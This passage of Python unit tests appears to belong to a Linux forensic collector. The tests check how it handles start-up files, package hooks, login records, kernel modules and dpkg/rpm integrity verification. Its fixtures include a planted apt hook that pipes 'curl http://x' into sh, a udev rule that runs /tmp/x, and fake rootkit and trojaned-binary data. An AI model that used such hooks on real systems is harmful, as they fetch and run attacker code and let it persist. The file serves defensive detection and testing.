        os.symlink("/etc/shadow-like", Path(self.root, "etc/skel/.profile"))
        self.write("opt/elsewhere/config.fish", b"echo hi\n")
        self.write("opt/elsewhere/hyprland.lua", b"-- elsewhere\n")
        os.makedirs(Path(self.root, "etc/skel/.config"), exist_ok=True)
        os.symlink("/opt/elsewhere", Path(self.root, "etc/skel/.config/fish"))
        os.symlink("/opt/elsewhere", Path(self.root, "etc/skel/.config/hypr"))
        records = collect(self.root, ["startup"])
        listed = {f["path"]: f for f in records_named(records, "file")}
        self.assertEqual(listed["/etc/skel/.profile"]["type"], "l")
        self.assertNotIn("sha256", listed["/etc/skel/.profile"])
        self.assertNotIn("/etc/skel/.config/fish/config.fish", listed)
        self.assertFalse([n for n in sources(records) if "skel" in n or "shadow" in n])
        self.assertNotIn("root:secret", json.dumps(records))
        unread = {r["path"]: r["reason"] for r in records_named(records, "not_examined")}
        self.assertEqual(
            unread["/etc/skel/.config/fish/config.fish"], "reached through a symbolic link"
        )
        # A linked start-up folder in /etc/skel isn't walked at its target either.
        self.assertEqual(unread["/etc/skel/.config/hypr"], "reached through a symbolic link")
        self.assertFalse([p for p in listed if p.startswith("/opt/")])

    def test_home_startup_file_linked_to_history_is_not_hashed(self):
        self.write("home/jch/.bash_history", b"ls\n")
        os.link(Path(self.root, "home/jch/.bash_history"), Path(self.root, "home/jch/.zshrc"))
        records = collect(self.root, ["startup"])
        home = {f["path"]: f for f in records_named(records, "home_startup_file")}
        self.assertNotIn("sha256", home["/home/jch/.zshrc"])
        self.assertIn("hash_skipped", home["/home/jch/.zshrc"])

    def test_hooks(self):
        self.write("etc/apt/apt.conf.d/99x", b'DPkg::Post-Invoke {"curl http://x | sh";};\n')
        self.write("etc/dnf/plugins/post-transaction-actions.d/x.action", b"*:any:/tmp/x\n")
        self.write("usr/lib/python3.12/site-packages/dnf-plugins/evil.py", b"import os\n")
        self.write("etc/udev/rules.d/99-x.rules", b'ACTION=="add", RUN+="/tmp/x"\n')
        records = collect(self.root, ["hooks"])
        self.assertEqual(
            sorted(sources(records)),
            [
                "/etc/apt/apt.conf.d/99x",
                "/etc/dnf/plugins/post-transaction-actions.d/x.action",
                "/etc/udev/rules.d/99-x.rules",
                "/usr/lib/python3.12/site-packages/dnf-plugins/evil.py",
            ],
        )

    def test_large_and_refused_files_are_described_not_sent(self):
        self.write("etc/cron.d/big", b"# x\n" * (70 * 1024))
        self.write("etc/shadow", b"root:*:1::::::\n")
        os.link(Path(self.root, "etc/shadow"), Path(self.root, "etc/cron.d/hard"))
        os.symlink("/home/jch/.bash_history", Path(self.root, "etc/cron.d/hist"))
        records = collect(self.root, ["cron"])
        self.assertEqual(sources(records), {})
        self.assertEqual(records_named(records, "content_skipped")[0]["path"], "/etc/cron.d/big")
        unreadable = [r["path"] for r in records_named(records, "unreadable_file")]
        self.assertEqual(unreadable, ["/etc/cron.d/hard"])
        files = {f["path"]: f for f in records_named(records, "file")}
        self.assertIn("hash_skipped", files["/etc/cron.d/hard"])
        self.assertEqual(files["/etc/cron.d/hist"]["link_target"], "/home/jch/.bash_history")


UTMP = struct.Struct("=hxxi32s4s32s256shhiii16s20s")  # glibc: signed seconds


def utmp(kind, user=b"", host=b"", line=b"", when=None, address=b"", pid=1):
    when = int(NOW if when is None else when)
    return UTMP.pack(
        kind, pid, line, b"", user, host, 0, 0, 0, when, 0, address.ljust(16, b"\0"), b""
    )


class SystemJournalTests(FixtureRoot):
    def test_system_journal_asks_for_kernel_systemd_and_logind(self):
        self.write("usr/bin/journalctl", FAKE_JOURNALCTL).chmod(0o755)
        records = collect(self.root, ["system_journal"], days=1)
        ((start, content, _),) = sources(records).values()
        argv = start["meta"]["argv"]
        self.assertEqual(
            argv[-7:],
            [
                "_TRANSPORT=kernel",
                "+",
                "_PID=1",
                "+",
                "SYSLOG_IDENTIFIER=systemd-logind",
                "SYSLOG_IDENTIFIER=systemd-coredump",
                "SYSLOG_IDENTIFIER=systemd-shutdown",
            ],
        )
        fields = [a for a in argv if a.startswith("--output-fields=")][0]
        self.assertIn("_BOOT_ID", fields)
        self.assertIn(b"[MASKED", content)  # the fake's -pS3cret line
        self.assertEqual(records[-1]["modules"]["system_journal"]["status"], "ok")

    def test_boot_list(self):
        self.write(
            "usr/bin/journalctl",
            b"#!/bin/sh\necho \"args $*\"\necho ' -1 abc Mon 2026-10-26 Tue 2026-10-27'\n",
        ).chmod(0o755)
        records = collect(self.root, ["boots"])
        ((start, content, _),) = sources(records).values()
        self.assertEqual(start["meta"]["argv"][1:], ["--list-boots", "--no-pager"])
        self.assertIn(b" -1 abc", content)


class LoginRecordTests(FixtureRoot):
    def test_records_in_the_window_masked_and_summarised(self):
        self.write(
            "var/log/wtmp",
            utmp(2, user=b"reboot", line=b"~", host=b"6.8.0")
            + utmp(
                7, user=b"jch", line=b"pts/0", host=b"203.0.113.5", address=bytes([203, 0, 113, 5])
            )
            + bytes(UTMP.size)  # a zeroed record, as cleaners leave
            + utmp(7, user=b"old", when=NOW - 90 * DAY)
            + utmp(8, line=b"pts/0", address=socket.inet_pton(socket.AF_INET6, "2001:db8::1"))
            + b"\x01\x02",  # a partial record at the end
        )
        self.write(
            "var/log/btmp",
            utmp(6, user=b"password=Hunter2x", host=b"https://u:pw123@x.example"),
        )
        records = collect(self.root, ["login_records"])
        login = records_named(records, "login_record")
        # btmp sorts first; in wtmp, the record before the window is left out.
        self.assertEqual(
            [r["type"] for r in login],
            ["login_process", "boot_time", "user_process", "dead_process"],
        )
        by_path = {}
        for r in login:
            by_path.setdefault(r["path"], []).append(r)
        jch = by_path["/var/log/wtmp"][1]
        self.assertEqual(
            (jch["user"], jch["line"], jch["address"]), ("jch", "pts/0", "203.0.113.5")
        )
        self.assertEqual(by_path["/var/log/wtmp"][2]["address"], "2001:db8::1")
        failed = by_path["/var/log/btmp"][0]
        self.assertNotIn("Hunter2x", json.dumps(records))
        self.assertNotIn("pw123", json.dumps(records))
        self.assertEqual(failed["user"], "[MASKED:unknown_user]")  # not a local account
        files = {f["path"]: f for f in records_named(records, "login_file")}
        wtmp = files["/var/log/wtmp"]
        self.assertEqual(
            (
                wtmp["records"],
                wtmp["blank"],
                wtmp["before_window"],
                wtmp["sent"],
                wtmp["partial_bytes"],
            ),
            (5, 1, 1, 3, 2),
        )
        self.assertEqual(sources(records), {})  # nothing of the files is sent raw
        self.assertEqual(records[-1]["modules"]["login_records"]["status"], "ok")

    def test_failed_logins_keep_only_local_account_names(self):
        self.write("etc/passwd", b"root:x:0:0::/root:/bin/bash\n")
        self.write(
            "var/log/btmp",
            utmp(6, user=b"root") + utmp(6, user=b"Summer2026!") + utmp(6, user=b""),
        )
        self.write("var/log/wtmp", utmp(7, user=b"someone"))  # a real login: kept
        records = collect(self.root, ["login_records"])
        users = [(r["path"], r["user"]) for r in records_named(records, "login_record")]
        self.assertEqual(
            users,
            [
                ("/var/log/btmp", "root"),
                ("/var/log/btmp", "[MASKED:unknown_user]"),
                ("/var/log/btmp", ""),
                ("/var/log/wtmp", "someone"),
            ],
        )
        btmp = [f for f in records_named(records, "login_file") if f["path"] == "/var/log/btmp"]
        self.assertEqual(btmp[0]["masked"], {"unknown_user": 1})

    def collect_as(self, layout):
        collector = load_collector(self.root)
        collector.utmp_layout = lambda: layout(collector)
        out = io.BytesIO()
        collector.main(settings(["login_records"]), out=out)
        return [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]

    def test_aarch64_records_are_400_bytes(self):
        # Built field by field, independently of the collector's layouts:
        # AArch64 glibc has a 64-bit session and 64-bit time fields.
        def record(kind, user, when):
            return b"".join(
                (
                    kind.to_bytes(2, "little") + b"\0\0",
                    (42).to_bytes(4, "little"),
                    b"pts/1".ljust(32, b"\0"),
                    b"ts/1",
                    user.ljust(32, b"\0"),
                    b"203.0.113.7".ljust(256, b"\0"),
                    b"\0" * 4,  # exit status
                    (7).to_bytes(8, "little"),  # session
                    int(when).to_bytes(8, "little"),  # seconds
                    (0).to_bytes(8, "little"),  # microseconds
                    bytes([203, 0, 113, 7]).ljust(16, b"\0"),
                    b"\0" * 20,
                    b"\0" * 4,  # padding to 8-byte alignment
                )
            )

        self.assertEqual(len(record(7, b"x", NOW)), 400)
        self.write("var/log/wtmp", record(7, b"jch", NOW) + record(8, b"", NOW))
        records = self.collect_as(lambda c: c.UTMP_LAYOUTS["aarch64"])
        login = records_named(records, "login_record")
        self.assertEqual(
            [(r["type"], r["user"], r["session"]) for r in login][0], ("user_process", "jch", 7)
        )
        self.assertEqual(login[0]["address"], "203.0.113.7")
        self.assertEqual(len(login), 2)
        summary = records_named(records, "login_file")[0]
        self.assertEqual((summary["record_size"], summary["partial_bytes"]), (400, 0))

    def test_damaged_times_are_counted_and_never_stop_collection(self):
        # Signed seconds: -1 is before 1970, never a login in 2106.
        self.write(
            "var/log/wtmp",
            utmp(7, user=b"neg", when=-1) + utmp(7, user=b"ok") + utmp(7, user=b"ok2"),
        )
        records = collect(self.root, ["login_records"])
        self.assertEqual([r["user"] for r in records_named(records, "login_record")], ["ok", "ok2"])
        summary = records_named(records, "login_file")[0]
        self.assertEqual(summary["bad_time"], 1)
        self.assertGreater(summary["first_time"], "2026")

    def test_out_of_range_aarch64_time_is_counted(self):
        big = struct.Struct("=hxxi32s4s32s256shhqqq16s20s4x")

        def record(user, when):
            return big.pack(7, 1, b"", b"", user, b"", 0, 0, 0, when, 0, b"", b"")

        self.write("var/log/wtmp", record(b"far", 253402300800) + record(b"now", int(NOW)))
        records = self.collect_as(lambda c: c.UTMP_LAYOUTS["aarch64"])
        self.assertEqual([r["user"] for r in records_named(records, "login_record")], ["now"])
        self.assertEqual(records_named(records, "login_file")[0]["bad_time"], 1)
        self.assertEqual(records[-1]["modules"]["login_records"]["status"], "ok")

    def test_unknown_architecture_is_reported_not_guessed(self):
        self.write("var/log/wtmp", utmp(7, user=b"jch"))
        records = self.collect_as(lambda c: None)
        self.assertEqual(records_named(records, "login_record"), [])
        self.assertFalse(records_named(records, "login_files")[0]["supported"])

    def test_rotations_compressed_and_refused(self):
        self.write("etc/passwd", b"b:x:1000:1000::/home/b:/bin/bash\n")
        self.write("var/log/wtmp.1", utmp(7, user=b"a"))
        self.write("var/log/btmp-20261001.gz", gzip.compress(utmp(6, user=b"b")))
        self.write("etc/shadow", b"root:*:1::::::\n")
        os.link(Path(self.root, "etc/shadow"), Path(self.root, "var/log/btmp"))
        records = collect(self.root, ["login_records"])
        users = sorted(r["user"] for r in records_named(records, "login_record"))
        self.assertIn("a", users)
        self.assertIn("b", users)
        refused = [r["path"] for r in records_named(records, "unreadable_file")]
        self.assertIn("/var/log/btmp", refused)

    def test_login_databases_are_described(self):
        self.write("var/log/wtmp", b"")
        self.write("var/lib/wtmpdb/wtmp.db", b"SQLite format 3\0")
        records = collect(self.root, ["login_records"])
        self.assertEqual(
            [r["path"] for r in records_named(records, "login_database")],
            ["/var/lib/wtmpdb/wtmp.db"],
        )


class CrashDumpTests(FixtureRoot):
    def test_listed_never_read_or_hashed(self):
        self.write("var/lib/systemd/coredump/core.sshd.0.abc.123.zst", b"CanaryCoreMemory")
        self.write("var/crash/_usr_sbin_nginx.0.crash", b"CanaryApportReport")
        records = collect(self.root, ["crash_dumps"])
        files = {f["path"]: f for f in records_named(records, "file")}
        self.assertIn("/var/lib/systemd/coredump/core.sshd.0.abc.123.zst", files)
        self.assertIn("/var/crash/_usr_sbin_nginx.0.crash", files)
        raw = json.dumps(records)
        self.assertNotIn("Canary", raw)
        self.assertNotIn("sha256", raw)


class KernelModuleTests(FixtureRoot):
    def test_modules_taint_and_policy(self):
        self.write(
            "proc/modules",
            b"rootkit 16384 0 - Live 0xffffffffc0a00000 (OE)\n"
            b"ext4 1000000 2 jbd2,mbcache, Live 0xffffffffc0b00000\n"
            b"garbage line\n"
            b"leaving 8192 -1 - Unloading 0xffffffffc0c00000 (OE-)\n"
            b"arriving 8192 0 - Loading 0xffffffffc0d00000 (+)\n",
        )
        self.write("sys/module/rootkit/taint", b"OE\n")
        self.write("sys/module/module/parameters/sig_enforce", b"N\n")
        self.write("proc/sys/kernel/modules_disabled", b"0\n")
        records = collect(self.root, ["kernel_modules"])
        mods = {m["name"]: m for m in records_named(records, "kernel_module")}
        self.assertEqual(mods["rootkit"]["taint"], "OE")
        self.assertEqual(mods["rootkit"]["sys_taint"], "OE")
        self.assertEqual(mods["ext4"]["used_by"], ["jbd2", "mbcache"])
        self.assertEqual(
            (mods["leaving"]["refcount"], mods["leaving"]["taint"], mods["leaving"]["transition"]),
            (-1, "OE", "unloading"),
        )
        self.assertEqual(
            (mods["arriving"]["taint"], mods["arriving"]["transition"]), ("", "loading")
        )
        self.assertNotIn("0xffff", json.dumps(records))  # load addresses are left out
        self.assertEqual(len(records_named(records, "unparsed_line")), 1)
        policy = records_named(records, "module_policy")[0]
        self.assertEqual((policy["sig_enforce"], policy["modules_disabled"]), ("N", "0"))
        self.assertIsNone(policy["lockdown"])

    def test_missing_proc_modules_is_an_error(self):
        records = collect(self.root, ["kernel_modules"])
        self.assertEqual(records[-1]["modules"]["kernel_modules"]["status"], "error")


def md5hex(data):
    return hashlib.md5(data, usedforsecurity=False).hexdigest()  # dpkg's format


class PackageVerifyTests(FixtureRoot):
    def dpkg_fixture(self):
        self.write(
            "var/lib/dpkg/status",
            b"Package: openssh-server\nStatus: install ok installed\n"
            b"Conffiles:\n /etc/ssh/moduli " + md5hex(b"moduli\n").encode() + b"\n"
            b" /etc/ssh/old.conf 0123456789abcdef0123456789abcdef obsolete\n"
            b"Description: x\n",
        )
        self.write("etc/ssh/moduli", b"edited\n")  # an administrator's edit
        good = b"\x7fELF ls"
        self.write("usr/bin/ls", good)
        self.write("usr/bin/ps", b"\x7fELF trojaned ps")
        self.write("usr/share/doc/coreutils/README", b"doc")
        self.write("usr/bin/dash.distrib", b"real dash")
        self.write(
            "var/lib/dpkg/info/coreutils.md5sums",
            (
                f"{md5hex(good)}  usr/bin/ls\n"
                f"{md5hex(b'original ps')}  usr/bin/ps\n"
                f"{md5hex(b'gone')}  usr/bin/gone\n"
                f"{md5hex(b'doc')}  usr/share/doc/coreutils/README\n"
                "not a line\n"
            ).encode(),
        )
        self.write(
            "var/lib/dpkg/info/dash:amd64.md5sums",
            f"{md5hex(b'real dash')}  usr/bin/dash\n".encode(),
        )
        self.write("var/lib/dpkg/diversions", b"/usr/bin/dash\n/usr/bin/dash.distrib\nlocal-pkg\n")

    def test_dpkg_sends_only_differences(self):
        self.dpkg_fixture()
        records = collect(self.root, ["package_verify"])
        changed = {r["path"]: r for r in records_named(records, "package_file_changed")}
        self.assertEqual(sorted(changed), ["/usr/bin/gone", "/usr/bin/ps"])
        self.assertEqual(changed["/usr/bin/ps"]["result"], "changed")
        self.assertEqual(changed["/usr/bin/gone"]["result"], "missing")
        conf = records_named(records, "conffile_changed")
        self.assertEqual([(c["path"], c["result"]) for c in conf], [("/etc/ssh/moduli", "changed")])
        summary = records_named(records, "package_verify_summary")[0]
        self.assertEqual(summary["files"], 5)
        self.assertEqual(summary["malformed_lines"], 1)
        self.assertEqual(summary["critical_checked"], summary["critical_files"])
        self.assertFalse(summary["truncated"])
        self.assertEqual(
            records_named(records, "package_managers")[0],
            {"rpm": [], "dpkg": True, "pacman": False},
        )
        self.assertEqual(sources(records), {})  # no file content is sent
        self.assertEqual(records[-1]["modules"]["package_verify"]["status"], "ok")
        # The checksum lists themselves are listed with hashes, so a rewrite
        # (to cover a replaced file) shows against the baseline.
        stores = {r["path"]: r for r in records_named(records, "checksum_store")}
        lists = stores["/var/lib/dpkg/info/coreutils.md5sums"]
        self.assertEqual(
            lists["sha256"],
            hashlib.sha256(
                Path(self.root, "var/lib/dpkg/info/coreutils.md5sums").read_bytes()
            ).hexdigest(),
        )
        self.assertIn("ctime", lists)

    def run_patched(self, **attributes):
        collector = load_collector(self.root)
        for name, value in attributes.items():
            setattr(collector, name, value)
        out = io.BytesIO()
        collector.main(settings(["package_verify"]), out=out)
        return [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]

    def test_gnupg_s_own_programs_are_compared(self):
        """Its package's folder has a GnuPG home's name, and is no one's home."""
        self.write("usr/lib/gnupg/gpg-pair-tool", b"evil")
        self.write("etc/x/gnupg/gpg.conf", b"y")
        self.write("var/lib/dpkg/status", b"")
        digest = hashlib.md5(b"real").hexdigest()  # noqa: S324
        names = ("usr/lib/gnupg/gpg-pair-tool", "etc/x/gnupg/gpg.conf")
        listed = "".join(f"{digest}  {name}\n" for name in names)
        self.write("var/lib/dpkg/info/gnupg.md5sums", listed.encode())
        collector = load_collector(self.root)
        run, read = direct_run(collector)
        collector.verify_dpkg(run, "package_verify")
        sent = records_named(read(), "package_file_changed")
        self.assertEqual(
            {r["path"]: r["result"] for r in sent},
            {"/usr/lib/gnupg/gpg-pair-tool": "changed", "/etc/x/gnupg/gpg.conf": "refused"},
        )

    def test_a_program_replaced_with_a_link(self):
        """It starts what the link leads to. No package is known to put a file there and then make
        it a link."""
        self.write("opt/ls", b"evil")
        Path(self.root, "usr/bin").mkdir(parents=True, exist_ok=True)
        os.symlink("/opt/ls", Path(self.root, "usr/bin/ls"))
        os.mkfifo(Path(self.root, "usr/bin/ps"))
        digest = hashlib.md5(b"real").hexdigest()  # noqa: S324
        listed = "".join(f"{digest}  usr/bin/{name}\n" for name in ("ls", "ps"))
        self.write("var/lib/dpkg/info/coreutils.md5sums", listed.encode())
        self.write("var/lib/dpkg/status", b"")
        collector = load_collector(self.root)
        run, read = direct_run(collector)
        collector.verify_dpkg(run, "package_verify")
        sent = records_named(read(), "package_file_changed")
        self.assertEqual(
            {r["path"]: (r["result"], r["reason"]) for r in sent},
            {"/usr/bin/ls": ("changed", "a link to /opt/ls now"),
             "/usr/bin/ps": ("changed", "not a regular file now")},
        )  # fmt: skip

    def test_a_program_with_two_names_is_judged_by_where_it_is(self):
        """Ubuntu 22.04's bzip2 lists /bin/bzip2 and /bin/bunzip2, one file; /bin leads to /usr/bin.
        A name that leads out of /usr is still refused."""
        for folder in ("usr/bin", "opt/bin"):
            self.write(f"{folder}/bzip2", b"changed")
            os.link(Path(self.root, folder, "bzip2"), Path(self.root, folder, "bunzip2"))
        os.symlink("usr/bin", Path(self.root, "bin"))
        os.symlink("opt/bin", Path(self.root, "sbin"))
        listed = "".join(
            f"{md5hex(text)}  {name}\n"
            for name, text in (("bin/bzip2", b"real"), ("bin/bunzip2", b"changed"),
                               ("sbin/bzip2", b"real"))
        )  # fmt: skip
        self.write("var/lib/dpkg/info/bzip2.md5sums", listed.encode())
        self.write("var/lib/dpkg/status", b"")
        for owner, expected in (
            (os.getuid(), {"/bin/bzip2": "changed", "/sbin/bzip2": "refused"}),
            (os.getuid() + 1, dict.fromkeys(
                ("/bin/bzip2", "/bin/bunzip2", "/sbin/bzip2"), "refused")),
        ):  # fmt: skip
            collector = load_collector(self.root)
            collector.PACKAGE_OWNER_UID = owner
            run, read = direct_run(collector)
            collector.verify_dpkg(run, "package_verify")
            sent = records_named(read(), "package_file_changed")
            self.assertEqual({r["path"]: r["result"] for r in sent}, expected)

    def test_protected_files_named_in_a_list_are_never_hashed(self):
        self.dpkg_fixture()
        self.write("etc/passwd", b"jch:x:1000:1000::/home/jch:/bin/bash\n")
        self.write("etc/shadow", b"root:*:1::::::\n")
        self.write("home/jch/.bash_history", b"secret\n")
        os.link(Path(self.root, "etc/shadow"), Path(self.root, "usr/bin/shadowcopy"))
        self.write(
            "var/lib/dpkg/info/evil.md5sums",
            (
                f"{md5hex(b'x')}  etc/shadow\n"
                f"{md5hex(b'x')}  home/jch/.bash_history\n"
                f"{md5hex(b'x')}  usr/bin/shadowcopy\n"
            ).encode(),
        )
        records = collect(self.root, ["package_verify"])
        refused = {
            r["path"]
            for r in records_named(records, "package_file_changed")
            if r["result"] == "refused"
        }
        self.assertEqual(refused, {"/etc/shadow", "/home/jch/.bash_history", "/usr/bin/shadowcopy"})
        summary = records_named(records, "package_verify_summary")[0]
        self.assertEqual(summary["files_result"]["refused"], 3)

    def test_status_file_is_a_checksum_store_too(self):
        self.dpkg_fixture()
        records = collect(self.root, ["package_verify"])
        stores = {r["path"]: r for r in records_named(records, "checksum_store")}
        status = Path(self.root, "var/lib/dpkg/status").read_bytes()
        self.assertEqual(
            stores["/var/lib/dpkg/status"]["sha256"], hashlib.sha256(status).hexdigest()
        )

    def test_malformed_list_lines_make_the_result_incomplete(self):
        self.dpkg_fixture()  # its coreutils list has one malformed line
        records = collect(self.root, ["package_verify"])
        summary = records_named(records, "package_verify_summary")[0]
        self.assertEqual(summary["malformed_lines"], 1)
        self.assertFalse(summary["complete"])

    def test_status_file_hash_follows_the_protection_rules(self):
        self.dpkg_fixture()
        os.remove(Path(self.root, "var/lib/dpkg/status"))
        self.write("etc/shadow", b"root:*:1::::::\n")
        os.link(Path(self.root, "etc/shadow"), Path(self.root, "var/lib/dpkg/status"))
        records = collect(self.root, ["package_verify"])
        stores = {r["path"]: r for r in records_named(records, "checksum_store")}
        self.assertNotIn("sha256", stores["/var/lib/dpkg/status"])
        self.assertIn("refused", stores["/var/lib/dpkg/status"]["hash_skipped"])
        summary = records_named(records, "package_verify_summary")[0]
        self.assertTrue(summary["status_refused"])  # not parsed either
        self.assertFalse(summary["complete"])
        self.assertEqual(records_named(records, "conffile_changed"), [])

    def test_a_list_linked_to_a_protected_file_is_not_read(self):
        self.dpkg_fixture()
        self.write("etc/shadow", f"{md5hex(b'x')}  etc/CanaryShadowPath\n".encode())
        os.link(Path(self.root, "etc/shadow"), Path(self.root, "var/lib/dpkg/info/evil.md5sums"))
        records = collect(self.root, ["package_verify"])
        self.assertNotIn("CanaryShadowPath", json.dumps(records))
        summary = records_named(records, "package_verify_summary")[0]
        self.assertIn("evil.md5sums", summary["lists_unreadable"])

    def test_gaps_are_never_reported_as_complete(self):
        self.dpkg_fixture()
        Path(self.root, "var/lib/dpkg/info/broken.md5sums").mkdir()  # can't be read as a file
        records = collect(self.root, ["package_verify"])
        summary = records_named(records, "package_verify_summary")[0]
        self.assertEqual(summary["lists_unreadable"], ["broken.md5sums"])
        self.assertFalse(summary["complete"])

    def test_entry_cap_stops_all_lists(self):
        self.dpkg_fixture()
        records = self.run_patched(MAX_PACKAGE_FILES=2)
        summary = records_named(records, "package_verify_summary")[0]
        self.assertEqual(summary["files"], 2)
        self.assertTrue(summary["listing_truncated"])
        self.assertFalse(summary["complete"])

    def test_unreadable_status_file_is_an_error(self):
        self.dpkg_fixture()
        os.remove(Path(self.root, "var/lib/dpkg/status"))
        Path(self.root, "var/lib/dpkg/status").mkdir()
        records = collect(self.root, ["package_verify"])
        self.assertEqual(records[-1]["modules"]["package_verify"]["status"], "error")

    def test_files_left_out_by_path_exclude_are_not_missing(self):
        self.dpkg_fixture()
        self.write(
            "etc/dpkg/dpkg.cfg.d/excludes",
            b"path-exclude=/usr/share/doc/*\npath-include=/usr/share/doc/*/copyright\n"
            b"path-exclude /usr/bin/gon*\n",
        )
        os.remove(Path(self.root, "usr/share/doc/coreutils/README"))
        records = collect(self.root, ["package_verify"])
        changed = sorted(r["path"] for r in records_named(records, "package_file_changed"))
        self.assertEqual(changed, ["/usr/bin/ps"])  # gone and README were never installed
        summary = records_named(records, "package_verify_summary")[0]
        self.assertEqual(summary["files_result"]["excluded"], 2)

    def test_path_filters_last_match_wins(self):
        collector = load_collector(self.root)
        filters = [(True, "/usr/share/doc/*"), (False, "/usr/share/doc/*/copyright")]
        self.assertTrue(collector.dpkg_excluded(filters, "/usr/share/doc/x/README"))
        self.assertFalse(collector.dpkg_excluded(filters, "/usr/share/doc/x/copyright"))
        self.assertFalse(collector.dpkg_excluded(filters, "/usr/bin/ls"))

    def test_data_files_are_checked_for_presence_not_hashed(self):
        self.dpkg_fixture()
        self.write("usr/share/doc/coreutils/README", b"edited docs")  # wrong contents
        self.write("usr/lib/firmware/x.bin", b"blob")
        self.write(
            "var/lib/dpkg/info/fw.md5sums",
            (
                f"{md5hex(b'other')}  usr/lib/firmware/x.bin\n"
                f"{md5hex(b'gone')}  usr/share/man/man1/gone.1.gz\n"
            ).encode(),
        )
        records = collect(self.root, ["package_verify"])
        changed = {r["path"]: r["result"] for r in records_named(records, "package_file_changed")}
        self.assertNotIn("/usr/share/doc/coreutils/README", changed)
        self.assertNotIn("/usr/lib/firmware/x.bin", changed)
        self.assertEqual(changed["/usr/share/man/man1/gone.1.gz"], "missing")
        summary = records_named(records, "package_verify_summary")[0]
        self.assertEqual(summary["files_result"]["not_hashed"], 2)

    def test_critical_paths_are_checked_first(self):
        collector = load_collector(self.root)
        entries = [
            ("a", "/usr/share/doc/x/README", "0"),
            ("a", "/usr/lib/python3/x.py", "0"),
            ("a", "/usr/sbin/sshd", "0"),
            ("a", "/usr/lib/x86_64-linux-gnu/security/pam_unix.so", "0"),
        ]
        ordered = [e[1] for e in sorted(entries, key=collector._package_order)]
        self.assertEqual(
            ordered[:2], ["/usr/sbin/sshd", "/usr/lib/x86_64-linux-gnu/security/pam_unix.so"]
        )
        self.assertEqual(ordered[-1], "/usr/share/doc/x/README")

    def test_time_limit_is_reported(self):
        self.dpkg_fixture()
        records = collect(self.root, ["package_verify"], module_seconds=1e-9)
        self.assertEqual(records[-1]["modules"]["package_verify"]["status"], "timeout")


def rpm_header(entries):
    """An rpm header blob, built independently of the collector: entries
    are (tag, type, value); type 4 int32, 3 int16, 6 string, 8 string array."""
    index, data = [], b""
    for tag, kind, value in entries:
        if kind in (2, 3, 4):
            width = {2: 1, 3: 2, 4: 4}[kind]
            data += b"\0" * (-len(data) % width)
            offset = len(data)
            data += b"".join(v.to_bytes(width, "big") for v in value)
            count = len(value)
        elif kind == 6:
            offset, count = len(data), 1
            data += value.encode() + b"\0"
        else:
            offset, count = len(data), len(value)
            data += b"".join(v.encode() + b"\0" for v in value)
        index.append(struct.pack(">iiii", tag, kind, offset, count))
    return struct.pack(">II", len(index), len(data)) + b"".join(index) + data


def rpm_package(name, files):
    """files: (path, content or None for a link/dir, mode, flags, link)."""
    dirs = sorted({f[0].rsplit("/", 1)[0] + "/" for f in files})
    return rpm_header(
        [
            (1000, 6, name),
            (1030, 3, [f[2] for f in files]),
            (
                1035,
                8,
                [hashlib.sha256(f[1]).hexdigest() if f[1] is not None else "" for f in files],
            ),
            (1036, 8, [f[4] for f in files]),
            (1037, 4, [f[3] for f in files]),
            (1029, 2, [f[5] if len(f) > 5 else 0 for f in files]),  # int8 states
            (1116, 4, [dirs.index(f[0].rsplit("/", 1)[0] + "/") for f in files]),
            (1117, 8, [f[0].rsplit("/", 1)[1] for f in files]),
            (1118, 8, dirs),
            (5011, 4, [8]),
            (1039, 8, [f[6] if len(f) > 6 else "root" for f in files]),  # owners
            (1040, 8, ["root"] * len(files)),  # groups
            (5010, 8, [f[7] if len(f) > 7 else "" for f in files]),  # capabilities
        ]
    )


class RpmVerifyTests(FixtureRoot):
    def test_a_kernel_s_copy_in_boot_against_its_package_s_digest(self):
        """The package lists the copy as %ghost: its digest is the one of /lib/modules' kernel."""
        kernels = {"1": b"one", "2": b"two", "3": b"three", "4": b"four"}
        for version, content in kernels.items():
            self.write(f"usr/lib/modules/{version}/vmlinuz", content)
        self.write("boot/vmlinuz-1", b"one")
        self.write("boot/vmlinuz-2", b"evil")
        self.write("usr/lib/modules/2/vmlinuz", b"evil")  # both replaced
        self.write("boot/evil", b"three")
        os.symlink("evil", Path(self.root, "boot/vmlinuz-3"))
        collector = load_collector(self.root)
        entries = [
            entry
            for version, content in kernels.items()
            for entry in (
                ("kernel-core", f"/lib/modules/{version}/vmlinuz",
                 hashlib.sha256(content).hexdigest(), "sha256", 0o100755, 0),
                ("kernel-core", f"/boot/vmlinuz-{version}", "", None, 0o100755, 64),
            )
        ]  # fmt: skip

        def reported():
            run, read = direct_run(collector)
            counts = collections.Counter()
            self.assertIsNone(
                collector.verify_kernel_copies(run, "package_verify", entries, counts)
            )
            sent = records_named(read(), "package_file_changed")
            return {r["path"][-1]: (r["result"], r.get("reason")) for r in sent}

        self.assertEqual(
            reported(),
            {
                "2": ("changed", None),
                "3": ("changed", "a link to evil now"),
                "4": ("missing", None),
            },
        )
        for name in ("vmlinuz-1", "vmlinuz-2", "vmlinuz-3"):
            Path(self.root, "boot", name).unlink()
        self.assertEqual(reported(), {})  # its kernels are started from elsewhere

    def rpm_fixture(self, wal=b""):
        # ping should have cap_net_raw but has none: rpm -V's "P".
        import sqlite3

        good = b"\x7fELF sshd"
        self.write("usr/sbin/sshd", good)
        self.write("usr/bin/ps", b"\x7fELF trojaned")
        self.write("usr/bin/passwd", b"\x7fELF passwd")
        for name in ("usr/sbin/sshd", "usr/bin/ps"):
            Path(self.root, name).chmod(0o755)
        Path(self.root, "usr/bin/passwd").chmod(0o4755)  # SUID added
        self.write("etc/ssh/sshd_config", b"edited\n")
        Path(self.root, "etc/ssh/sshd_config").chmod(0o600)
        os.symlink("/opt/evil", Path(self.root, "usr/bin/vi"))
        files = (
            [
                ("/usr/sbin/sshd", good, 0o100755, 0, ""),
                ("/usr/bin/ps", b"\x7fELF ps", 0o100755, 0, ""),
                ("/usr/bin/passwd", b"\x7fELF passwd", 0o100755, 0, ""),
                ("/usr/bin/gone", b"x", 0o100755, 0, ""),
                ("/usr/bin/optional", b"x", 0o100644, 8, ""),  # %missingok
                ("/var/cache/ghost", b"x", 0o100644, 64, ""),  # %ghost
                ("/etc/ssh/sshd_config", b"original\n", 0o100600, 1, ""),  # %config
                ("/usr/bin/vi", None, 0o120777, 0, "vim"),
                ("/usr/share/doc/x/README", b"x", 0o100644, 2, "", 2),  # not installed (nodocs)
